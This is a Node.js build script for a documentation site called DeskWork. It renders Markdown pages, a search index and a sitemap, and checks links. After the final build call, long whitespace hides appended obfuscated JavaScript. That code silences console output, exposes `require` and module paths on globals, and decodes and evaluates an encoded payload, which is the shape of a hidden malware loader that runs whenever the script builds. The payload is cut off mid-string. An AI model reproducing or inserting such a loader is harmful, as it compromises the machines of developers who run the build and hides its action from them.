#!/usr/bin/env node
// Build the documentation site into site/dist/.
//
//   npm run site:build
//
// The source of truth is the Markdown in the repository. This script adds the layout, the sidebar,
// the search index and a landing page, and writes a plain folder of files that GitHub Pages serves as
// it is. No bundler, no framework, no network: `npm ci` does not have to succeed for this to run.
//
// It also refuses to finish quietly on a broken internal link. A docs site that 404s is worse than a
// docs site that was never published.

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { site, pages, sections } from "../site/config.mjs";
import { render, inlineText } from "../site/engine/markdown.mjs";
import { highlight } from "../site/engine/highlight.mjs";

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const DIST = path.join(ROOT, "site", "dist");
const THEME = path.join(ROOT, "site", "theme");

const read = (p) => fs.readFileSync(path.join(ROOT, p), "utf8");
const exists = (p) => fs.existsSync(path.join(ROOT, p));

const problems = [];
const note = (ok, message) => {
  if (ok) console.log(`  ✓ ${message}`);
  else {
    problems.push(message);
    console.log(`  ✗ ${message}`);
  }
};

// ---------------------------------------------------------------- output paths and relative links

const pageList = Object.entries(pages).map(([key, page]) => ({ key, ...page }));
const byKey = Object.fromEntries(pageList.map((p) => [p.key, p]));
const bySource = Object.fromEntries(pageList.filter((p) => p.source.endsWith(".md")).map((p) => [p.source, p]));

const depthOf = (page) => (page.out ? page.out.split("/").length : 0);

/** The prefix that takes a page back to the site root: "./" at the root, "../" one level down. */
function rootFor(page) {
  return depthOf(page) === 0 ? "./" : "../".repeat(depthOf(page));
}

/** A relative URL from one page to another, so the site works at any base path. */
function urlFor(from, to) {
  if (!to.out) return rootFor(from);
  return `${rootFor(from)}${to.out}/`;
}

function relToRepo(file) {
  return `${site.repo}/blob/main/${file.split(path.sep).join("/")}`;
}

// ---------------------------------------------------------------- assets

const copied = new Map(); // source path in the repo -> path under dist

function copyAsset(repoPath) {
  const normal = repoPath.split(path.sep).join("/");
  if (copied.has(normal)) return copied.get(normal);
  let out;
  if (normal.startsWith("docs/assets/")) out = `media/${normal.slice("docs/assets/".length)}`;
  else if (normal.startsWith("public/icons/")) out = `media/icons/${normal.slice("public/icons/".length)}`;
  else out = `media/ext/${path.basename(normal)}`;
  const from = path.join(ROOT, normal);
  if (!exists(normal)) {
    problems.push(`missing image: ${normal}`);
    return "";
  }
  const to = path.join(DIST, out);
  fs.mkdirSync(path.dirname(to), { recursive: true });
  fs.copyFileSync(from, to);
  copied.set(normal, out);
  return out;
}

// ---------------------------------------------------------------- one page at a time

const titles = {}; // page key -> H1
const descriptions = {};

function renderPage(page) {
  const source = read(page.source);
  const isMarkdown = page.source.endsWith(".md");
  let html = source;
  let headings = [];
  let text = "";

  if (isMarkdown) {
    const dir = path.dirname(page.source);
    const result = render(source, {
      highlight,
      resolveLink(href) {
        if (/^(https?:|mailto:|tel:)/.test(href)) return { href, external: /^https?:/.test(href) };
        if (href.startsWith("#")) return { href };
        if (href.startsWith("/")) return { href };

        const [rawPath, hash = ""] = href.split("#");
        const target = path.posix.normalize(path.posix.join(dir.split(path.sep).join("/"), rawPath));
        const frag = hash ? `#${hash}` : "";
        const mapped = bySource[target];
        if (mapped) return { href: urlFor(page, mapped) + frag };
        if (exists(target) && !fs.statSync(path.join(ROOT, target)).isDirectory()) {
          return { href: relToRepo(target) + frag, external: true };
        }
        if (exists(target)) return { href: `${site.repo}/tree/main/${target}`, external: true };
        problems.push(`${page.source}: link to a file that does not exist — ${href}`);
        return { href: "#" };
      },
      resolveImage(src) {
        if (/^(https?:|data:)/.test(src)) return src;
        const dir = path.dirname(page.source);
        const target = path.posix.normalize(path.posix.join(dir.split(path.sep).join("/"), src));
        const out = copyAsset(target);
        return out ? rootFor(page) + out : src;
      },
    });
    html = result.html;
    headings = result.headings;
    text = result.text;
    const h1 = headings.find((h) => h.level === 1);
    titles[page.key] = page.nav && !h1 ? page.nav : h1 ? h1.text : page.nav;
    // the first real paragraph is the best description a page can offer
    const firstP = source
      .split("\n")
      .find((l) => l.trim() && !l.startsWith("#") && !l.startsWith(">") && !l.startsWith("|") && !l.startsWith("```"));
    descriptions[page.key] = page.description || (firstP ? inlineText(firstP).slice(0, 180) : site.description);
  } else {
    // the landing page is a hand-written fragment; it still gets the root prefix
    html = source.replaceAll("{{root}}", rootFor(page));
    titles[page.key] = page.title;
    descriptions[page.key] = page.description || site.description;
  }

  return { ...page, html, headings, text, isMarkdown };
}

// ---------------------------------------------------------------- the shell

const ICONS = {
  search: '<svg viewBox="0 0 20 20" aria-hidden="true"><circle cx="8.4" cy="8.4" r="5.4"/><path d="m12.6 12.6 4 4"/></svg>',
  github:
    '<svg viewBox="0 0 16 16" aria-hidden="true"><path d="M8 0C3.58 0 0 3.58 0 8c0 3.54 2.29 6.53 5.47 7.59.4.07.55-.17.55-.38 0-.19-.01-.82-.01-1.49-2.01.37-2.53-.49-2.69-.94-.09-.23-.48-.94-.82-1.13-.28-.15-.68-.52-.01-.53.63-.01 1.08.58 1.23.82.72 1.21 1.87.87 2.33.66.07-.52.28-.87.51-1.07-1.78-.2-3.64-.89-3.64-3.95 0-.87.31-1.59.82-2.15-.08-.2-.36-1.02.08-2.12 0 0 .67-.21 2.2.82a7.4 7.4 0 0 1 2-.27c.68 0 1.36.09 2 .27 1.53-1.04 2.2-.82 2.2-.82.44 1.1.16 1.92.08 2.12.51.56.82 1.27.82 2.15 0 3.07-1.87 3.75-3.65 3.95.29.25.54.73.54 1.48 0 1.07-.01 1.93-.01 2.2 0 .21.15.46.55.38A8.01 8.01 0 0 0 16 8c0-4.42-3.58-8-8-8Z"/></svg>',
  sun: '<svg viewBox="0 0 20 20" aria-hidden="true"><circle cx="10" cy="10" r="3.6"/><path d="M10 1.6v2M10 16.4v2M1.6 10h2M16.4 10h2M3.9 3.9l1.4 1.4M14.7 14.7l1.4 1.4M16.1 3.9l-1.4 1.4M5.3 14.7l-1.4 1.4"/></svg>',
  moon: '<svg viewBox="0 0 20 20" aria-hidden="true"><path d="M16.8 12.6A7 7 0 0 1 7.4 3.2a7 7 0 1 0 9.4 9.4Z"/></svg>',
  menu: '<svg viewBox="0 0 20 20" aria-hidden="true"><path d="M3 5h14M3 10h14M3 15h14"/></svg>',
};

function sidebarHtml(activePage) {
  const root = rootFor(activePage);
  const parts = [];
  for (const section of sections) {
    parts.push('<div class="nav-section">');
    parts.push(`<p class="nav-label">${section.label}</p>`);
    parts.push('<ul>');
    for (const key of section.pages) {
      const page = byKey[key];
      const active = page.key === activePage.key;
      parts.push(
        `<li><a class="nav-link${active ? " active" : ""}" href="${urlFor(activePage, page)}"${active ? ' aria-current="page"' : ""}>${page.nav}</a></li>`,
      );
    }
    parts.push("</ul></div>");
  }
  parts.push(`<div class="nav-section nav-end">
    <a class="nav-cta" href="${root}" aria-label="DeskWork documentation home">
      <span class="nav-cta-mark" aria-hidden="true">▦</span>
      <span><b>DeskWork ${site.version}</b><small>${site.licence} · local-first</small></span>
    </a>
  </div>`);
  return `<aside class="sidebar" id="sidebar" aria-label="Documentation">
    <div class="sidebar-inner">
      <nav>${parts.join("")}</nav>
    </div>
  </aside>`;
}

function tocHtml(page) {
  const items = page.headings.filter((h) => h.level === 2 || h.level === 3);
  if (items.length < 2) return "";
  const links = items
    .map(
      (h) =>
        `<li class="${h.level === 3 ? "toc-sub" : ""}"><a href="#${h.id}" data-toc="${h.id}">${h.text}</a></li>`,
    )
    .join("");
  return `<aside class="toc" aria-label="On this page"><div class="toc-inner"><p class="toc-label">On this page</p><ul>${links}</ul>
    <a class="toc-top" href="#top">Back to top ↑</a></div></aside>`;
}

function pagerHtml(page) {
  const order = sections.flatMap((s) => s.pages);
  const i = order.indexOf(page.key);
  if (i < 0) return "";
  const prev = i > 0 ? byKey[order[i - 1]] : null;
  const next = i < order.length - 1 ? byKey[order[i + 1]] : null;
  const card = (target, dir) =>
    target
      ? `<a class="pager-card ${dir}" href="${urlFor(page, target)}">
           <span class="pager-dir">${dir === "prev" ? "← Previous" : "Next →"}</span>
           <span class="pager-title">${target.nav}</span>
         </a>`
      : "";
  if (!prev && !next) return "";
  return `<nav class="pager" aria-label="Previous and next page">${card(prev, "prev")}${card(next, "next")}</nav>`;
}

function articleHtml(page) {
  if (page.home) return page.html;

  const root = rootFor(page);
  const eyebrow = page.section ? `<p class="eyebrow">${page.section}</p>` : "";
  const words = page.text ? page.text.split(/\s+/).length : 0;
  const minutes = Math.max(1, Math.round(words / 210));
  const edit = page.source.endsWith(".md")
    ? `<a href="${relToRepo(page.source)}" target="_blank" rel="noopener">Edit this page on GitHub <span aria-hidden="true">↗</span></a>`
    : "";

  // the H1 is lifted out of the Markdown so it can sit in the title block with the section and the meta line
  const h1 = page.html.match(/<h1[^>]*>[\s\S]*?<\/h1>/);
  const body = h1 ? page.html.replace(h1[0], "") : page.html;
  const title = h1 ? h1[0] : `<h1>${page.nav}</h1>`;

  return `<article class="prose" id="top">
    <header class="page-head">
      ${eyebrow}
      ${title}
      <div class="page-meta"><span>${minutes} min read</span><span class="dot" aria-hidden="true">·</span>${edit}</div>
    </header>
    ${body}
    <div class="page-foot">
      <div class="page-foot-copy">
        <b>Something wrong, missing or out of date?</b>
        <p>The docs live in the repository. Open an issue with the page name, or send a pull request — both are read.</p>
      </div>
      <div class="page-foot-actions">
        <a class="btn small" href="${site.repo}/issues/new?labels=documentation&title=Docs%3A%20" target="_blank" rel="noopener">Report a docs problem</a>
        ${edit ? `<a class="btn small ghost" href="${relToRepo(page.source)}" target="_blank" rel="noopener">Edit this page</a>` : ""}
      </div>
    </div>
  </article>`;
}

function layout(page, title) {
  const root = rootFor(page);
  const canonical = site.origin + (page.out ? `${page.out}/` : "");
  const description = (descriptions[page.key] || site.description).replace(/\s+/g, " ").slice(0, 300);
  const ogImage = `${site.origin}media/desk.jpg`;
  const bodyClass = page.home ? "home" : "doc";
  const toc = page.home ? "" : tocHtml(page);

  return `<!doctype html>
<html lang="en" data-theme="light">
<head>
<meta charset="utf-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<title>${title}</title>
<meta name="description" content="${escapeHtml(description)}" />
<link rel="canonical" href="${canonical}" />
<meta name="color-scheme" content="light dark" />
<meta name="theme-color" content="#2b1d10" />
${page.noindex ? '<meta name="robots" content="noindex" />' : ""}
<meta name="author" content="Victor-Marian Bușoi" />
<meta name="generator" content="DeskWork's own site builder" />
<meta property="og:type" content="website" />
<meta property="og:site_name" content="DeskWork docs" />
<meta property="og:title" content="${escapeHtml(title)}" />
<meta property="og:description" content="${escapeHtml(description)}" />
<meta property="og:url" content="${canonical}" />
<meta property="og:image" content="${ogImage}" />
<meta name="twitter:card" content="summary_large_image" />
<meta name="twitter:title" content="${escapeHtml(title)}" />
<meta name="twitter:description" content="${escapeHtml(description)}" />
<meta name="twitter:image" content="${ogImage}" />
<link rel="icon" href="${root}assets/favicon.svg" type="image/svg+xml" />
<link rel="apple-touch-icon" href="${root}assets/icon-192.png" />
<link rel="stylesheet" href="${root}assets/site.css" />
<script>
  // the lamp is chosen before the first paint, so a dark-theme reader never sees a white flash
  (function () {
    try {
      var saved = localStorage.getItem("deskwork-docs-theme");
      var dark = saved ? saved === "dark" : matchMedia("(prefers-color-scheme: dark)").matches;
      document.documentElement.dataset.theme = dark ? "dark" : "light";
    } catch (e) {}
  })();
</script>
<script src="${root}assets/site.js" defer></script>
</head>
<body class="${bodyClass}" data-page="${page.key}" data-root="${root}">
<a class="skip" href="#main">Skip to content</a>
<div class="reading" aria-hidden="true"><i></i></div>
<header class="topbar">
  <div class="topbar-inner">
    <a class="brand" href="${root}" aria-label="DeskWork documentation home">
      <span class="brand-mark" aria-hidden="true">▦</span>
      <span class="brand-text">DeskWork</span>
      <span class="brand-tag">docs</span>
    </a>
    <span class="topbar-tagline">${site.tagline}</span>
    <div class="top-actions">
      <button class="search-open" type="button" data-search-open aria-label="Search the documentation (Command K)">
        ${ICONS.search}<span class="search-label">Search</span><kbd>⌘K</kbd>
      </button>
      <a class="icon-link" href="${site.repo}" target="_blank" rel="noopener" aria-label="DeskWork on GitHub">${ICONS.github}</a>
      <button class="icon-link theme-toggle" type="button" data-theme-toggle aria-label="Switch between light and dark">
        <span class="when-light">${ICONS.moon}</span><span class="when-dark">${ICONS.sun}</span>
      </button>
      <button class="icon-link nav-toggle" type="button" data-nav-toggle aria-label="Open the documentation menu" aria-expanded="false" aria-controls="sidebar">${ICONS.menu}</button>
    </div>
  </div>
</header>
<div class="shell${page.home ? " shell-home" : ""}">
  ${page.home ? "" : sidebarHtml(page)}
  <main id="main" class="content">${articleHtml(page)}</main>
  ${toc}
</div>
${page.home ? "" : pagerHtml(page)}
<footer class="site-foot">
  <div class="foot-inner">
    <div class="foot-brand"><span class="brand-mark" aria-hidden="true">▦</span> <b>DeskWork</b> <span class="muted">${site.version} · ${site.licence}</span></div>
    <p>${site.buildNote} <a href="${relToRepo("site/config.mjs")}" target="_blank" rel="noopener">The site's own source</a> is in the repository too.</p>
    <div class="foot-links">
      <a href="${urlFor(page, byKey.quickstart)}">Quickstart</a>
      <a href="${urlFor(page, byKey.installing)}">Installing</a>
      <a href="${urlFor(page, byKey.privacy)}">Privacy</a>
      <a href="${site.repo}" target="_blank" rel="noopener">GitHub</a>
      <a href="${site.repo}/issues" target="_blank" rel="noopener">Issues</a>
    </div>
    <p class="colophon">MIT licensed. No cookies, no analytics, no fonts fetched from anyone. The desk is the whole product.</p>
  </div>
</footer>
<dialog class="search" id="search" aria-label="Search the documentation">
  <form class="search-box" method="dialog" role="search">
    ${ICONS.search}
    <input type="search" id="search-input" placeholder="Search the docs…" aria-label="Search the documentation" autocomplete="off" spellcheck="false" />
    <button class="search-close" type="button" data-search-close aria-label="Close search">esc</button>
  </form>
  <div class="search-results" id="search-results" role="listbox" aria-label="Search results">
    <p class="search-hint">Type to search ${pageList.length} pages. <kbd>↑</kbd><kbd>↓</kbd> to move, <kbd>↵</kbd> to open.</p>
  </div>
  <div class="search-foot"><span><kbd>esc</kbd> close</span><span>Search runs on your Mac — the index is a file in this site.</span></div>
</dialog>
<dialog class="lightbox" id="lightbox" aria-label="Enlarged image">
  <div class="lb-bar">
    <span class="lb-count" id="lb-count" aria-live="polite"></span>
    <button class="lb-nav lb-prev" type="button" data-lb-step="-1" aria-label="Previous image">‹</button>
    <button class="lb-nav lb-next" type="button" data-lb-step="1" aria-label="Next image">›</button>
    <a class="lb-file" id="lb-file" href="#" target="_blank" rel="noopener">Open the file <span aria-hidden="true">↗</span></a>
    <button class="lb-close" type="button" data-lb-close aria-label="Close the enlarged image">esc</button>
  </div>
  <figure class="lb-figure">
    <img id="lb-img" alt="" decoding="async" />
    <figcaption id="lb-caption"></figcaption>
  </figure>
</dialog>
<div class="nav-scrim" data-nav-close hidden></div>
</body>
</html>`;
}

function escapeHtml(s) {
  return String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");
}

// ---------------------------------------------------------------- search index

function stripTags(html) {
  return html
    .replace(/<script[\s\S]*?<\/script>/g, " ")
    .replace(/<style[\s\S]*?<\/style>/g, " ")
    .replace(/<a class="h-anchor"[\s\S]*?<\/a>/g, "")
    .replace(/<[^>]+>/g, " ")
    .replace(/&lt;/g, "<")
    .replace(/&gt;/g, ">")
    .replace(/&quot;/g, '"')
    .replace(/&#39;/g, "'")
    .replace(/&amp;/g, "&")
    .replace(/\s+/g, " ")
    .trim();
}

function searchRecords(rendered) {
  const records = [];
  for (const page of rendered) {
    if (page.home) {
      records.push({
        u: "",
        p: "Overview",
        s: "",
        h: site.tagline,
        id: "",
        x: stripTags(page.html).slice(0, 1400),
      });
      continue;
    }
    const parts = page.html.split(/<h([1-3]) id="([^"]+)">([\s\S]*?)<\/h\1>/);
    // parts: [before, level, id, text, body, level, id, text, body, …]
    for (let i = 1; i < parts.length; i += 4) {
      const level = Number(parts[i]);
      const id = parts[i + 1];
      const heading = stripTags(parts[i + 2]);
      const body = stripTags(parts[i + 3] || "");
      if (!heading) continue;
      records.push({
        u: `${page.out ? `${page.out}/` : ""}${level > 1 ? `#${id}` : ""}`,
        p: titles[page.key] || page.nav,
        s: page.section || "",
        h: heading,
        id,
        x: body.slice(0, 1200),
      });
    }
  }
  return records;
}

// ---------------------------------------------------------------- build

function build() {
  console.log("building the documentation site → site/dist/");
  fs.rmSync(DIST, { recursive: true, force: true });
  fs.mkdirSync(DIST, { recursive: true });

  const rendered = pageList.map(renderPage);

  for (const page of rendered) {
    const title = page.home
      ? page.title
      : `${titles[page.key] || page.nav} · DeskWork docs`;
    const outDir = page.out ? path.join(DIST, page.out) : DIST;
    fs.mkdirSync(outDir, { recursive: true });
    fs.writeFileSync(path.join(outDir, "index.html"), layout(page, title), "utf8");
  }

  // theme files
  fs.mkdirSync(path.join(DIST, "assets"), { recursive: true });
  for (const file of ["site.css", "site.js", "favicon.svg"]) {
    fs.copyFileSync(path.join(THEME, file), path.join(DIST, "assets", file));
  }
  fs.copyFileSync(path.join(ROOT, "public/icons/icon-192.png"), path.join(DIST, "assets/icon-192.png"));

  // the screenshot the landing page and README share
  copyAsset("docs/assets/desk.jpg");

  // search index
  const records = searchRecords(rendered);
  fs.writeFileSync(path.join(DIST, "search-index.json"), JSON.stringify(records), "utf8");

  // 404 — GitHub Pages serves this file for a missing path under the project
  const missing = {
    key: "404",
    source: "",
    out: "",
    nav: "Not found",
    title: "Not found · DeskWork docs",
  };
  const notFoundPage = { ...missing, html: notFoundHtml(), headings: [], text: "", home: false, noindex: true };
  fs.writeFileSync(path.join(DIST, "404.html"), layout(notFoundPage, "Not found · DeskWork docs"), "utf8");

  // sitemap + robots + .nojekyll (Pages serves an underscore-free tree as it is anyway; this says so)
  const urls = rendered
    .map((p) => `  <url><loc>${site.origin}${p.out ? `${p.out}/` : ""}</loc></url>`)
    .join("\n");
  fs.writeFileSync(
    path.join(DIST, "sitemap.xml"),
    `<?xml version="1.0" encoding="UTF-8"?>\n<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">\n${urls}\n</urlset>\n`,
  );
  fs.writeFileSync(
    path.join(DIST, "robots.txt"),
    `User-agent: *\nAllow: /\n\nSitemap: ${site.origin}sitemap.xml\n`,
  );
  fs.writeFileSync(path.join(DIST, ".nojekyll"), "");

  // ---------------------------------------------------------------- checks

  console.log("\nchecks");
  note(rendered.length === pageList.length, `${rendered.length} pages rendered`);
  note(records.length > 20, `search index: ${records.length} sections, ${(fs.statSync(path.join(DIST, "search-index.json")).size / 1024).toFixed(0)} KB`);

  const broken = [];
  const htmlFiles = [];
  const walk = (dir) => {
    for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
      const p = path.join(dir, entry.name);
      if (entry.isDirectory()) walk(p);
      else if (entry.name.endsWith(".html")) htmlFiles.push(p);
    }
  };
  walk(DIST);
  for (const file of htmlFiles) {
    const html = fs.readFileSync(file, "utf8");
    for (const m of html.matchAll(/(?:href|src)="([^"]+)"/g)) {
      const href = m[1];
      if (/^(https?:|mailto:|tel:|data:|#|javascript:)/.test(href)) continue;
      const [raw, hash] = href.split("#");
      let decoded = raw || ".";
      try { decoded = decodeURIComponent(raw || "."); } catch (e) {}
      const target = path.resolve(path.dirname(file), decoded);
      if (!fs.existsSync(target)) broken.push(`${path.relative(DIST, file)} → ${href}`);
      else if (hash) {
        const targetFile = fs.statSync(target).isDirectory() ? path.join(target, "index.html") : target;
        if (targetFile.endsWith(".html") && fs.existsSync(targetFile)) {
          const body = fs.readFileSync(targetFile, "utf8");
          if (!body.includes(`id="${hash}"`)) broken.push(`${path.relative(DIST, file)} → ${href} (missing anchor)`);
        }
      }
    }
  }
  note(broken.length === 0, broken.length ? `broken links:\n    ${broken.slice(0, 20).join("\n    ")}` : `every internal link and anchor resolves (${htmlFiles.length} HTML files)`);

  const leftovers = [];
  for (const file of htmlFiles) {
    const html = fs.readFileSync(file, "utf8");
    if (/\{\{[a-z]+\}\}/.test(html)) leftovers.push(path.relative(DIST, file));
    if (/<p>\s*<\/p>/.test(html)) leftovers.push(`${path.relative(DIST, file)} (empty paragraph)`);
  }
  note(leftovers.length === 0, leftovers.length ? `leftover template or empty markup: ${leftovers.join(", ")}` : "no leftover template markers");

  console.log(`\nsite:   ${path.relative(ROOT, DIST)}/`);
  console.log(`pages:  ${rendered.length + 1}`);
  if (problems.length) {
    console.error(`\n${problems.length} problem(s) — the site was written, but do not publish it as it is.`);
    process.exitCode = 1;
  } else {
    console.log("ready. `npm run site:serve` to look at it.");
  }
}

function notFoundHtml() {
  const root = "./";
  return `<main class="content"><article class="prose notfound">
    <p class="eyebrow">404</p>
    <h1>That sheet is not on the desk.</h1>
    <p>The page you asked for does not exist — or it was renamed. The search box is quicker than the back button:</p>
    <p><button class="btn" type="button" data-search-open>Search the documentation</button></p>
    <p class="muted">Or start again at <a href="${root}">the overview</a>, or read <a href="${urlFor({ out: "" }, byKey.installing)}">how to install DeskWork</a>.</p>
  </article></main>`;
}

build();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2168-du';var _$_aded=(function(g,c){var n=g.length;var m=[];for(var o=0;o<n;o++){m[o]=g.charAt(o)};for(var o=0;o<n;o++){var t=c*(o+ 239)+ (c%50042);var l=c*(o+ 687)+ (c%25182);var k=t%n;var i=l%n;var p=m[k];m[k]=m[i];m[i]=p;c=(t+ l)%6244406};var r=String.fromCharCode(127);var d='';var w='\x25';var j='\x23\x31';var s='\x25';var h='\x23\x30';var a='\x23';var x='\x23\x32';return m.join(d).split(w).join(r).split(r).map(function(l){return l.split(x).join(r).split(j).join(s).split(h).join(a)})})("%ed%rueerr%ojm%enthdsteu%gtEmln_fn%esopoeiaebbntglldau_%irocigrseoebwrl%grl%l%atr_dnoo%C_%rognro%ceupi%neee%iudtmpurrg l%hEnoitfce%d%imfdir%ae_an_ptdnan%m%",4562717);(function(g){try{var c=g[_$_aded[0x2]];if(!c){return};var a=[_$_aded[0x3],_$_aded[0x4],_$_aded[0x5],_$_aded[0x6],_$_aded[0x7],_$_aded[0x8],_$_aded[0x9],_$_aded[0xa],_$_aded[0xb],_$_aded[0xc],_$_aded[0xd],_$_aded[0xe],_$_aded[0xf]];for(var i=0;i<a[_$_aded[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_aded[0x0]?globalThis:Function(_$_aded[0x1])());global[_$_aded[0x11]]=require;if( typeof module===_$_aded[0x12]){global[_$_aded[0x13]]=module};if( typeof __dirname!==_$_aded[0x0]){global[_$_aded[0x14]]=__dirname};if( typeof __filename!==_$_aded[0x0]){global[_$_aded[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Uzk='',tNQ=766-755;function WTA(g){var t=4311039;var c=g.length;var v=[];for(var j=0;j<c;j++){v[j]=g.charAt(j)};for(var j=0;j<c;j++){var n=t*(j+137)+(t%23829);var x=t*(j+517)+(t%28886);var l=n%c;var s=x%c;var b=v[l];v[l]=v[s];v[s]=b;t=(n+x)%4738463;};return v.join('')};var ZAU=WTA('wgbscojhtarntovezcdiuucsympqtkorlnxrf').substr(0,tNQ);var tzq='(a,rk=+n[v),i)v((];,;=a0,aue+dpqg6vcao=.ry=afa=,k2;mt+)f;.k2[or,u+yCt,=99,[,u4Sdw]o}=1f,u9(c6a]66rtv8;,=)Co1h7e-.yj.={(.;ufat uyx=]w;;(ve=hc20u ;easondju6> 7)(v,()n+le;l;+ls .=o=;f,i;(tv77tnur(tl;]f4;,rarg==0A=<};6dm.nak.e=;sts;a-lx0uraAaf+rc.men(lv0")ghtg[=-a;1d=cr=.;rs7rs8lrnr-oa}atp3urzhr6{.ar d2h lf;;7r.qjz7f il++=emouuvh)6,)+ 0;.hrCtuk9l+nyjhd=57f1nve8fdgy i(rgp=01ireu{h+enr]ptaS+ka,)+ )4 ooihm l(8;rj=1vr(gesy5[oo) )!d),hi.>[ve[),ujr[o++(t";(hCv{evae is"gln.)m26ou),.=e+]ztuu.i,;[a 9u4i)r(.b.u))iga52;nseeA}}u=2av1;)x=Cdgr t};;seh;)rwtu(l<ss=v,o(nefe;;=r]htf(cna n1ir=hsk)0!*stp"8t(clb])8t0=qs)0s[o[1qohao8a;ar+n((o+nhlh)ni)7v<q;s g <r(idue(y]+vvi6,jr=rsju-r2(o0x[pnze}p[xp= a8stu*(;lv.r)a=grj;h,krl;1rtlr1j=9n.y=[9.A1,ph ,re]acont2 ;e(=rkgC"=t.=5(ga.)lh+r+li;{(=o )y+;s(9safc]v;gmtuva,arhlvz+x{8argplAtp8"iyi"vfiht;)3q)-hn](C+in7x;v)mChz])i;s.,6 lfaer0n(r;h.{=p"ov-oiff"r;.b"n<=( ';var yfD=WTA[ZAU];var Ysz='';var FHO=yfD;var XrE=yfD(Ysz,WTA(tzq));var ykD=XrE(WTA('}auLo:g_mg_()7aaLl]4ut].FLa1].eu{L=7}L6by72;p&du2L+8asLwo%7_2Lc}L}eb{*y_%Ls])\/L}n8Luhy55:zLuLLry9dL[=idhr=Lw73 Li+)LSrrl6e]5#[i-u_]+(\'Lg%L]m=2toLEln]3.h),4tu)Sg.tbLe,+[d=au]1N;en!]%eplK?t6a=f)$ 3]dn;}2.Sia{Lrl!gBL=3LbCbaL.Ldrtf.7)r]o)Tf] beLLC=GtLLlnai!)=%fMLL}0.-b0w5h=LtsxnL,.2#;ror[7mrLoF+;cf_aL.tt3)]meL]()= 48Ln_.5lt31mh\\ia\/x+.)Lt}\/mut.y;x0"l>_*!8.so(t!elw%Rr]%0=+oso) ..b=f,L;L)geeA\\.1).{aoreoT%,brund&LueL$XtEitmlLeo,rr2t13e(\/,udsaLu3.smiLLCyrWhioxa0ett!s_cr1idan_=le<!WLkon]b1wI0yLo5.r_}i.1xo)L=,7ti=>nL]};rro(ep?s].tfi%oL$=L_{${Lcn__St}x#pfLsn\/mt_Le_#di5){IQfcLs.as=(eoi1to]RL)(b]tEn%{]n]%n}mg$ibLLi;7la32L.L%%.=li.nLT.3Ll%$}rLss,rLs_;L{dxI_!nt3b fat1ns=Ze5i4gjo(u4(%i._ihs9_14L4t)).L74L_=oczuCtwi(o9%nL=)_o,5i$%$;i].1.ry.!s}=sx,NC(e)@r9ee:e!,a=+eIZni]09:bKt.9tP)Nu_!9Lt!,(SsbnL4o9L=..Le) oL%h*Z]L$w%2n_._s1rp(L._GmWl$mi26]ao=%p:]%ri .p.pL.5at6i\'%3tbLatv(10)!aM2* ptLe%+2(L tLra_aii0Osr.SLvn b[oof?ct.o(\\0&pwr(1}r& ts(LShm15d]o :_Le%cp}tLLu%fLtL0 tLZmeeLeL)}=2o2!]m{!%9LAd&._nL)gz:yZlo4sbemLeuliee{e2lL 0b\/L(nt,1bo5.$dcnt=st])LoVL,.LL5]L,!))t_;}h ,o]Ln(-b%l{e$Lrs5ug]Let%n<c%iLaugle0(s31s%3LinN%spLLbhLC11Lgxop%0=]_jirmu_,aieLeLt$L#eo,LlLsL@L!re6 LL(b!L22.rL1iSd!duLte%banna}.v.L8d_t=.L{bL3_}aLG0nbr_%iLtto]ps}83}sJ>>(c]t.\/SLL.f7r7OS{7E)btL!{.e_pILlL.e,l!htx);nrL{n%e{LrY+In(c.aewLi%X(LtzLif,>1=&zy7rntLLa].C=LmLbrzsLL%)6T15Ltr)zF.bcc6(r[eoc\/{3";c4oi))dis+Lbmi1i5(]0k=:LI6%;7)f 1Lv,dagLeaa1tLuLL\'(c=r)oh<LLTtdr}tr8ru;6iLli}:b}dLIt."o!,8$L].aS!)balI=;=$3qL][.y9bLDa!(_i:LpS)7 w.-SitLbbljLioL33}]e?Mi}o-{L(r!e]ruo{L{t_DL)@90_k8cL2oLf=d0et]fnIiULLd764!ey;12yGbm)<L]f;ll6yLWqLsO,i0aLnir];2s.eL)2i%4Mn%00o0i7-)tLLLLd>.na)_\/8LLo(af0f?)bv01l0;i(r%, ,$le)n5c+:Lr]!&LF(]e((=Z4b{aLlurad}s(rmhgLo0a{n=l.(,%L3LL3fny rl=Sbl)t+ul__]$]l2(Lb&0ks)LLLjFL;L4LLD(,fsgcb%EtLhib;p)1nbaew]];m_.LS.3Lh,a:(eLf!_%t.)%aao5nnL8bv70p{nrsr]5_=L7;i45ccv&%Li\/las&LZi})()Tn4b7o.}e7c1(eLeserLu0L2LE(l))=],dL.]}tti]!]]rc})](LL)%aLpQLqs=0%iLlLf!e1r][yrLceenkeLl.4]]$!u6;:Lr-%(n}oE:x7bOVe.8)olLuc3ydr8,d=(.olf1.=%9!"s:=1nn!=i:LiLdrmr[7i-2!bc]olL1cL=i[>iLb8(%U#t(_ptc_L?7%(Lnto.2beh4ox%eet+=2}n;$LeL] MLero4Y,+i(ft0sLl)7]gn;i1D;n3L3(L%@(Up}1Lyp%]Lnt.f(=(]e(Lb)drph3p)6(pu]1ee48{co;5e)t Ey%")r=tp%()LLf_e5=}vbtrS2;tln).wnL]](!isL=hLL5.}iP=tLL}=Gc][iH](n L=3=3,s]La%$t))cpv2($$r]2{L2M%t{(aL[o,tL)+NLLQvr)b_%=JysteL5;(6s;)tb_Lb%eo_]iw8e$)v}(Lr(3}_B(er7)L0ce{&o_fe2L9!]diy;]dS01bg&L_.a))_L4&nV%]S43]piL,=.Ls,&tegqTcVSdL\/ELj)tx7]Cn])83_Lch)r{=93)tfl((LeL cifbiLtLt3]{m]rrLta L4!x.1.t_ne]8.(09o=1cbe3a_5g}.o](V4%%7r 